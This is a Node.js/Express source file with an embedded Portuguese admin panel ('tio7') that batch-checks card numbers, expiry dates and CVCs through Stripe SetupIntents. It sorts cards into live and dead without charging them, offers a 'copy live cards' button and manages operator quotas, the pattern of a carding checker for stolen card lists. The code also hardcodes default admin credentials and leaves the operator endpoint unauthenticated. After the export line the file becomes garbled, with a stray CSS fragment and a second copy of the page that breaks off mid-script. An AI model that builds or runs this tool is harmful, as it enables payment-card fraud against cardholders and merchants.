const express = require("express");
const app = express();
app.use(express.json({ limit: "1mb" }));
app.use(express.urlencoded({ extended: true, limit: "1mb" }));

const PORT = process.env.PORT || 3000;
const STRIPE_SECRET_KEY = String(process.env.STRIPE_SECRET_KEY || "").trim();
const ADM_USER = String(process.env.ADM_USER || "admin").trim();
const ADM_PASS = String(process.env.ADM_PASS || "admin123");
const CONCURRENCY = 5;
const MAX_BATCH = 50;
const operators = [{ user: ADM_USER, quota: 9999 }];

async function stripePost(path, params) {
  const form = new URLSearchParams();
  const walk = (prefix, v) => {
    if (v === undefined || v === null) return;
    if (typeof v === "object" && !Array.isArray(v)) {
      for (const [k, val] of Object.entries(v)) walk(`${prefix}[${k}]`, val);
    } else {
      form.append(prefix, String(v));
    }
  };
  for (const [k, v] of Object.entries(params || {})) walk(k, v);
  const r = await fetch(`https://api.stripe.com/v1${path}`, {
    method: "POST",
    headers: { Authorization: `Bearer ${STRIPE_SECRET_KEY}`, "Content-Type": "application/x-www-form-urlencoded" },
    body: form.toString()
  });
  const d = await r.json().catch(() => ({}));
  if (!r.ok) throw new Error(d?.error?.message || `HTTP ${r.status}`);
  return d;
}

function parseCard(raw) {
  const parts = String(raw || "").trim().split(/[|/:;\s]+/).map((s) => s.trim()).filter(Boolean);
  if (parts.length < 4) return { ok: false, err: "Use NUMERO|MES|ANO|CVC" };
  const number = parts[0].replace(/\D/g, "");
  const expMonth = Number(parts[1].replace(/\D/g, ""));
  let expYear = Number(parts[2].replace(/\D/g, ""));
  const cvc = parts[3].replace(/\D/g, "");
  if (expYear > 0 && expYear < 100) expYear += 2000;
  if (number.length < 12 || number.length > 19) return { ok: false, number, err: "Número inválido" };
  if (!expMonth || expMonth < 1 || expMonth > 12) return { ok: false, number, err: "Mês inválido" };
  if (!expYear || expYear < 2024 || expYear > 2045) return { ok: false, number, err: "Ano inválido" };
  if (cvc.length < 3 || cvc.length > 4) return { ok: false, number, err: "CVC inválido" };
  return { ok: true, number, expMonth, expYear, cvc };
}

async function verifyOne(raw) {
  const p = parseCard(raw);
  if (!p.ok) return { raw, apto: false, verdict: "NÃO APTO 😔", msg: p.err };
  if (!STRIPE_SECRET_KEY) return { raw, last4: p.number.slice(-4), apto: false, verdict: "NÃO APTO 😔", msg: "STRIPE_SECRET_KEY ausente" };
  try {
    const pm = await stripePost("/payment_methods", { type: "card", card: { number: p.number, exp_month: p.expMonth, exp_year: p.expYear, cvc: p.cvc } });
    const cust = await stripePost("/customers", { payment_method: pm.id, metadata: { mode: "setup_intent_no_charge" } });
    const si = await stripePost("/setup_intents", { customer: cust.id, payment_method: pm.id, usage: "off_session", confirm: true });
    const apto = si.status === "succeeded";
    return { raw, last4: pm.card?.last4 || p.number.slice(-4), brand: pm.card?.brand || "card", apto, verdict: apto ? "APTO 😊" : "NÃO APTO 😔", msg: si.id };
  } catch (e) {
    return { raw, last4: p.number.slice(-4), apto: false, verdict: "NÃO APTO 😔", msg: e.message || "Falha Stripe" };
  }
}

async function verifyBatch(list) {
  const out = new Array(list.length);
  let i = 0;
  const workers = Array.from({ length: Math.min(CONCURRENCY, list.length) }, async () => {
    while (true) {
      const idx = i++;
      if (idx >= list.length) break;
      out[idx] = await verifyOne(list[idx]);
    }
  });
  await Promise.all(workers);
  return out;
}

app.post(["/api/adm-login", "/adm-login"], (req, res) => {
  const u = String(req.body?.user || "").trim();
  const p = String(req.body?.pass || "");
  if (u === ADM_USER && p === ADM_PASS) return res.json({ ok: true, user: u });
  return res.status(401).json({ ok: false, error: "Credenciais inválidas" });
});

app.post(["/api/verify", "/verify"], async (req, res) => {
  const line = String(req.body?.card || req.body?.line || "").trim();
  if (!line) return res.status(400).json({ ok: false, error: "Cartão vazio" });
  return res.json({ ok: true, result: await verifyOne(line) });
});

app.post(["/api/verify-batch", "/verify-batch"], async (req, res) => {
  const list = Array.isArray(req.body?.items)
    ? req.body.items.map((x) => String(x || "").trim()).filter(Boolean)
    : String(req.body?.text || "").split(/\r?\n/).map((x) => x.trim()).filter(Boolean);
  if (!list.length) return res.status(400).json({ ok: false, error: "Lista vazia" });
  if (list.length > MAX_BATCH) return res.status(400).json({ ok: false, error: "Máximo de 50 por vez" });
  const results = await verifyBatch(list);
  const liveCount = results.filter((r) => r.apto).length;
  return res.json({ ok: true, total: results.length, liveCount, notAptCount: results.length - liveCount, results });
});

app.post(["/api/operators", "/operators"], (req, res) => {
  const username = String(req.body?.username || "").trim();
  const password = String(req.body?.password || "");
  const quota = Math.max(1, Number(req.body?.quota || 10));
  if (!username || password.length < 4) return res.status(400).json({ ok: false, error: "Usuário ou senha inválidos" });
  const found = operators.find((o) => o.user.toLowerCase() === username.toLowerCase());
  if (found) found.quota = quota;
  else operators.push({ user: username, quota });
  return res.json({ ok: true, operators });
});

app.get("*", (req, res) => {
  res.setHeader("Content-Type", "text/html; charset=utf-8");
  res.send(`<!DOCTYPE html><html lang="pt-BR"><head><meta charset="UTF-8"/><meta name="viewport" content="width=device-width,initial-scale=1.0"/><title>tio7 // ADM</title><style>
*{box-sizing:border-box}body{margin:0;min-height:100vh;background:#070913;color:#e6f7ff;font-family:monospace;padding:14px}
.wrap{max-width:540px;margin:0 auto}.top,.box{background:#0b1122;border:1px solid #1e3a5f;border-radius:14px;padding:14px;margin-bottom:14px}
.top{display:flex;justify-content:space-between;align-items:center;gap:8px;flex-wrap:wrap}.title{color:#00f0ff;font-weight:800;font-size:17px;margin-bottom:10px}
input,textarea{width:100%;background:#060914;border:1px solid #243b5a;border-radius:10px;padding:11px;color:#e6f7ff;font-family:inherit;margin-bottom:8px}
.g2{display:grid;grid-template-columns:1.5fr 1fr;gap:8px}.btn{width:100%;background:#059669;color:#ecfdf5;border:1px solid #10b981;border-radius:10px;padding:12px;font-weight:800;cursor:pointer}
.row{display:flex;gap:6px;flex-wrap:wrap;margin-top:6px}.sub{background:#111c33;color:#bae6fd;border:1px solid #28436b;border-radius:8px;padding:8px 10px;font-size:11px;font-weight:700;cursor:pointer}
.sair{background:#7f1d1d;color:#fecaca;border:1px solid #ef4444;border-radius:8px;padding:6px 12px;font-weight:800;cursor:pointer}
pre{background:#050811;border:1px solid #1b2e4b;border-radius:10px;padding:10px;min-height:90px;max-height:260px;overflow:auto;white-space:pre-wrap;font-size:12px;color:#bbf7d0}
.hide{display:none}
</style></head><body><div class="wrap">
<div class="top"><div><b>tio7</b> <span style="color:#c084fc">[ADMIN]</span> <span style="color:#00f0ff">COTA: 9999</span></div><button id="sair" class="sair">SAIR</button></div>
<div id="loginBox" class="box hide"><div class="title">LOGIN ADMIN</div><input id="lu" placeholder="Usuário"/><input id="lp" type="password" placeholder="Senha"/><button id="lb" class="btn">ENTRAR</button><pre id="lout" style="min-height:40px"></pre></div>
<div id="mainBox">
<div class="box"><div class="title">VALIDAR CARTÃO PARA ASSINATURA</div><div class="g2"><input id="n" placeholder="Número do cartão"/><input id="e" placeholder="MM / AA"/></div><input id="c" placeholder="CVC"/><button id="b1" class="btn">VERIFICAR APTIDÃO PARA ASSINATURA</button><pre id="o1"></pre></div>
<div class="box"><div class="title">LISTA EM LOTE (ATÉ 50 POR VEZ)</div><div style="display:flex;justify-content:space-between;font-size:11px;color:#7dd3fc;margin-bottom:4px"><span>NUMERO|MES|ANO|CVC</span><span id="cnt">0 / 50</span></div><textarea id="list" rows="5" placeholder="4242424242424242|12|2028|123"></textarea><button id="b2" class="btn">VERIFICAR LISTA (ATÉ 50 • 5 SIMULTÂNEOS)</button><div class="row"><button id="dedup" class="sub">TIRAR DUPLICADOS</button><button id="cAptas" class="sub">COPIAR APTAS 😊</button><button id="cAll" class="sub">COPIAR TUDO</button><button id="clr" class="sub">LIMPAR</button></div><pre id="o2"></pre></div>
<div class="box"><div class="title">PAINEL ADMIN // GERENCIAR OPERADORES</div><input id="ou" placeholder="Novo usuário"/><input id="op" type="password" placeholder="Senha (mín. 4)"/><input id="oq" type="number" value="10"/><button id="ob" class="btn">SALVAR OPERADOR</button><div id="olist" style="margin-top:8px;font-size:12px;color:#93c5fd">Operadores: admin (COTA: 9999)</div></div>
</div></div><script>
const $=id=>document.getElementById(id);let last=[];
const lines=()=>$("list").value.split(/\\r?\\n/).map(s=>s.trim()).filter(Boolean);
const upd=()=>$("cnt").textContent=lines().length+" / 50";
$("list").addEventListener("input",upd);setInterval(upd,600);
const fmt=(r,i)=>(i+1)+". ["+(r.verdict||(r.apto?"APTO 😊":"NÃO APTO 😔"))+"] "+(r.brand?r.brand.toUpperCase()+" •••• "+r.last4:r.raw)+(r.msg?" -> "+r.msg:"");
const cp=async t=>{if(navigator.clipboard?.writeText)return navigator.clipboard.writeText(t);const a=document.createElement("textarea");a.value=t;document.body.appendChild(a);a.select();document.execCommand("copy");a.remove();};
$("sair").onclick=()=>{$("mainBox").classList.add("hide");$("loginBox").classList.remove("hide");};
$("lb").onclick=async()=>{const r=await fetch("/api/adm-login",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({user:$("lu").value.trim(),pass:$("lp").value})});const d=await r.json().catch(()=>null);if(r.ok&&d?.ok){$("loginBox").classList.add("hide");$("mainBox").classList.remove("hide");}else $("lout").textContent=d?.error||"Erro";};
$("b1").onclick=async()=>{const ep=$("e").value.split(/[^0-9]+/).filter(Boolean);const card=[$("n").value.replace(/\\D/g,""),ep[0]||"",ep[1]||"",$("c").value.replace(/\\D/g,"")].filter(Boolean).join("|");$("b1").disabled=true;$("o1").textContent="Verificando...";try{const r=await fetch("/api/verify",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({card})});const d=await r.json();$("o1").textContent=d?.ok?fmt(d.result,0):(d?.error||"Erro");}catch(e){$("o1").textContent=e.message;}$("b1").disabled=false;};
$("b2").onclick=async()=>{upd();const items=lines();if(!items.length)return $("o2").textContent="Lista vazia.";if(items.length>50)return $("o2").textContent="Máximo 50 por vez.";$("b2").disabled=true;$("o2").textContent="Verificando "+items.length+"...";try{const r=await fetch("/api/verify-batch",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({items})});const d=await r.json();if(d?.ok){last=d.results||[];$("o2").textContent="TOTAL: "+d.total+" | APTO 😊: "+d.liveCount+" | NÃO APTO 😔: "+d.notAptCount+"\\n\\n"+last.map(fmt).join("\\n");}else $("o2").textContent=d?.error||"Erro";}catch(e){$("o2").textContent=e.message;}$("b2").disabled=false;};
$("dedup").onclick=()=>{const u=[...new Set(lines())];$("list").value=u.join("\\n");upd();$("o2").textContent="Lista com "+u.length+" item(ns) únicos.";};
$("cAptas").onclick=async()=>{const a=last.filter(x=>x.apto);if(!a.length)return $("o2").textContent="Nenhuma APTO 😊.";const t=a.map(fmt).join("\\n");await cp(t);$("o2").textContent="Copiadas "+a.length+" APTO(S):\\n\\n"+t;};
$("cAll").onclick=async()=>{if(!$("o2").textContent)return;await cp($("o2").textContent);$("o2").textContent+="/n[COPIADO]";};
$("clr").onclick=()=>{$("list").value="";last=[];upd();$("o2").textContent="Limpo.";};
$("ob").onclick=async()=>{const r=await fetch("/api/operators",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({username:$("ou").value.trim(),password:$("op").value,quota:Number($("oq").value||10)})});const d=await r.json();if(d?.ok){$("olist").textContent="Operadores: "+d.operators.map(o=>o.user+" (COTA: "+o.quota+")").join(" • ");$("ou").value="";$("op").value="";}else $("olist").textContent=d?.error||"Erro";};
</script></body></html>`);
});

if (require.main === module) app.listen(PORT, () => console.log("Rodando na", PORT));
module.exports = (req, res) => app(req, res);;
      right: 18px;
      height: 2px;
      background: linear-gradient(90deg, transparent, #00f0ff, #a855f7, transparent);
    }
    .sec-title {
      font-size: 19px;
      font-weight: 800;
      line-height: 1.2;
      color: #00f0ff;
      text-shadow: 0 0 12px rgba(0, 240, 255, 0.35);
      margin: 0 0 14px;
      display: flex;
      gap: 8px;
      align-items: flex-start;
    }
    .diamond { color: #c084fc; font-size: 15px; margin-top: 2px; }
    .row-2 { display: grid; grid-template-columns: 1.5fr 1fr; gap: 10px; margin-bottom: 10px; }
    input, textarea {
      width: 100%;
      background: #060914;
      border: 1px solid rgba(56, 189, 248, 0.25);
      border-radius: 12px;
      padding: 13px 14px;
      color: #e6f7ff;
      font-family: inherit;
      font-size: 14px;
      margin-bottom: 10px;
      outline: none;
    }
    input:focus, textarea:focus {
      border-color: #00f0ff;
      box-shadow: 0 0 10px rgba(0, 240, 255, 0.2);
    }
    .btn-neon-green {
      width: 100%;
      background: linear-gradient(180deg, #059669 0%, #065f46 100%);
      border: 1px solid #10b981;
      color: #a7f3d0;
      padding: 14px 16px;
      border-radius: 12px;
      font-family: inherit;
      font-size: 15px;
      font-weight: 800;
      line-height: 1.25;
      letter-spacing: 0.6px;
      cursor: pointer;
      box-shadow: 0 0 18px rgba(16, 185, 129, 0.25);
    }
    .btn-neon-green:disabled { opacity: 0.6; cursor: not-allowed; }
    .btn-group { display: flex; flex-wrap: wrap; gap: 8px; margin-top: 4px; }
    .btn-sub {
      background: #0b1224;
      border: 1px solid rgba(0, 240, 255, 0.3);
      color: #bae6fd;
      padding: 9px 11px;
      border-radius: 10px;
      font-family: inherit;
      font-size: 11px;
      font-weight: 700;
      cursor: pointer;
    }
    .meta {
      display: flex;
      justify-content: space-between;
      align-items: center;
      font-size: 11px;
      color: #7dd3fc;
      margin-bottom: 6px;
    }
    pre.log {
      background: #050811;
      border: 1px solid rgba(0, 240, 255, 0.2);
      border-radius: 12px;
      padding: 12px;
      min-height: 110px;
      max-height: 280px;
      overflow: auto;
      white-space: pre-wrap;
      font-size: 12px;
      color: #dcfce7;
      margin: 12px 0 0;
    }
    .hidden { display: none; }
    .op-list { margin-top: 10px; font-size: 12px; color: #93c5fd; }
  </style>
</head>
<body>
  <div class="wrap">
    <div class="topbar">
      <div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap;">
        <span class="brand">tio7</span>
        <span class="badge-admin">ADMIN</span>
        <span id="quota-display" class="quota-txt">COTA: 9999</span>
      </div>
      <button id="btn-sair" class="btn-sair" type="button">SAIR</button>
    </div>

    <div id="login-box" class="panel hidden">
      <div class="sec-title"><span class="diamond">◇</span><div>ACESSO ADMIN</div></div>
      <input id="adm-user" type="text" placeholder="Usuário admin" />
      <input id="adm-pass" type="password" placeholder="Senha admin" />
      <button id="btn-login" class="btn-neon-green" type="button">ENTRAR NO PAINEL</button>
      <pre id="login-status" class="log" style="min-height:48px;">Modo liberado. Use SAIR para bloquear ou entre com credenciais.</pre>
    </div>

    <div id="app-body">
      <div class="panel">
        <div class="sec-title">
          <span class="diamond">◇</span>
          <div>VALIDAR CARTÃO<br/>PARA ASSINATURA</div>
        </div>
        <div class="row-2">
          <input id="cc-num" type="text" placeholder="Número do cartão" style="margin-bottom:0;" />
          <input id="cc-exp" type="text" placeholder="MM / AA" style="margin-bottom:0;" />
        </div>
        <input id="cc-cvc" type="text" placeholder="CVC (ex: 123)" />
        <button id="btn-single" class="btn-neon-green" type="button">
          VERIFICAR APTIDÃO<br/>PARA ASSINATURA
        </button>
        <pre id="single-log" class="log">Aguardando cartão (SetupIntent off_session • sem cobrança).</pre>
      </div>

      <div class="panel">
        <div class="sec-title">
          <span class="diamond">◇</span>
          <div>LISTA EM LOTE<br/>(ATÉ 50 POR VEZ)</div>
        </div>
        <div class="meta">
          <span>1 cartão por linha (NUMERO|MES|ANO|CVC)</span>
          <span id="list-count">0 / 50</span>
        </div>
        <textarea id="batch-list" rows="6" placeholder="4242424242424242|12|2028|123&#10;4000056655665561|05|2027|842"></textarea>
        <button id="btn-batch" class="btn-neon-green" type="button">
          VERIFICAR LISTA<br/>(ATÉ 50 • 5 SIMULTÂNEOS)
        </button>
        <div class="btn-group">
          <button id="btn-dedup" class="btn-sub" type="button">TIRAR DUPLICADOS</button>
          <button id="btn-copy-aptas" class="btn-sub" type="button">COPIAR APTAS 😊</button>
          <button id="btn-copy-all" class="btn-sub" type="button">COPIAR TUDO</button>
          <button id="btn-clear" class="btn-sub" type="button">LIMPAR</button>
        </div>
        <pre id="batch-log" class="log">Pronto para verificar até 50 cartões por vez sem cobrança.</pre>
      </div>

      <div class="panel">
        <div class="sec-title">
          <span class="diamond">◇</span>
          <div>PAINEL ADMIN //<br/>GERENCIAR OPERADORES</div>
        </div>
        <input id="op-user" type="text" placeholder="Novo usuário" />
        <input id="op-pass" type="password" placeholder="Senha (mín. 4)" />
        <input id="op-quota" type="number" value="10" min="1" />
        <button id="btn-add-op" class="btn-neon-green" type="button">SALVAR OPERADOR</button>
        <div id="op-list" class="op-list">Operadores ativos: admin (COTA: 9999)</div>
      </div>
    </div>
  </div>

  <script>
    const loginBox = document.getElementById("login-box");
    const appBody = document.getElementById("app-body");
    const btnSair = document.getElementById("btn-sair");
    const btnLogin = document.getElementById("btn-login");
    const loginStatus = document.getElementById("login-status");

    const ccNum = document.getElementById("cc-num");
    const ccExp = document.getElementById("cc-exp");
    const ccCvc = document.getElementById("cc-cvc");
    const btnSingle = document.getElementById("btn-single");
    const singleLog = document.getElementById("single-log");

    const batchList = document.getElementById("batch-list");
    const listCount = document.getElementById("list-count");
    const btnBatch = document.getElementById("btn-batch");
    const btnDedup = document.getElementById("btn-dedup");
    const btnCopyAptas = document.getElementById("btn-copy-aptas");
    const btnCopyAll = document.getElementById("btn-copy-all");
    const btnClear = document.getElementById("btn-clear");
    const batchLog = document.getElementById("batch-log");

    const opUser = document.getElementById("op-user");
    const opPass = document.getElementById("op-pass");
    const opQuota = document.getElementById("op-quota");
    const btnAddOp = document.getElementById("btn-add-op");
    const opList = document.getElementById("op-list");

    let lastBatchResults = [];

    function getLines() {
      return batchList.value.split(/\\r?\\n/).map((l) => l.trim()).filter(Boolean);
    }

    function updateCounter() {
      const n = getLines().length;
      listCount.textContent = n + " / 50";
    }

    ["input", "change", "keyup", "paste"].forEach((ev) => {
      batchList.addEventListener(ev, () => setTimeout(updateCounter, 0));
    });
    setInterval(updateCounter, 600);

    function formatResult(item, idx) {
      const verdict = item.verdict || (item.apto ? "APTO 😊" : "NÃO APTO 😔");
      const label = item.brand ? item.brand.toUpperCase() + " •••• " + item.last4 : item.raw;
      const info = item.message ? " -> " + item.message : item.setupIntentId ? " -> " + item.setupIntentId : "";
      return (idx + 1) + ". [" + verdict + "] " + label + info;
    }

    async function copyText(text) {
      if (navigator.clipboard && navigator.clipboard.writeText) {
        await navigator.clipboard.writeText(text);
        return;
      }
      const ta = document.createElement("textarea");
      ta.value = text;
      document.body.appendChild(ta);
      ta.select();
      document.execCommand("copy");
      document.body.removeChild(ta);
    }

    btnSair.addEventListener("click", () => {
      appBody.classList.add("hidden");
      loginBox.classList.remove("hidden");
      loginStatus.textContent = "Sessão encerrada.";
    });

    btnLogin.addEventListener("click", async () => {
      const user = document.getElementById("adm-user").value.trim();
      const pass = document.getElementById("adm-pass").value;
      loginStatus.textContent = "Entrando...";
      try {
        const r = await fetch("/api/adm-login", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ user, pass })
        });
        const data = await r.json().catch(() => null);
        if (r.ok && data && data.ok) {
          loginBox.classList.add("hidden");
          appBody.classList.remove("hidden");
        } else {
          loginStatus.textContent = (data && data.error) || "Falha no login.";
        }
      } catch (err) {
        loginStatus.textContent = "Erro: " + err.message;
      }
    });

    btnSingle.addEventListener("click", async () => {
      const num = ccNum.value.replace(/\\D/g, "");
      const expParts = ccExp.value.split(/[^0-9]+/).filter(Boolean);
      const mm = expParts[0] || "";
      const aa = expParts[1] || "";
      const cvc = ccCvc.value.replace(/\\D/g, "");
      const line = [num, mm, aa, cvc].filter(Boolean).join("|");

      if (!line) {
        singleLog.textContent = "[ERRO] Preencha o cartão.";
        return;
      }

      btnSingle.disabled = true;
      singleLog.textContent = "Validando aptidão para assinatura (sem cobrança)...";
      try {
      
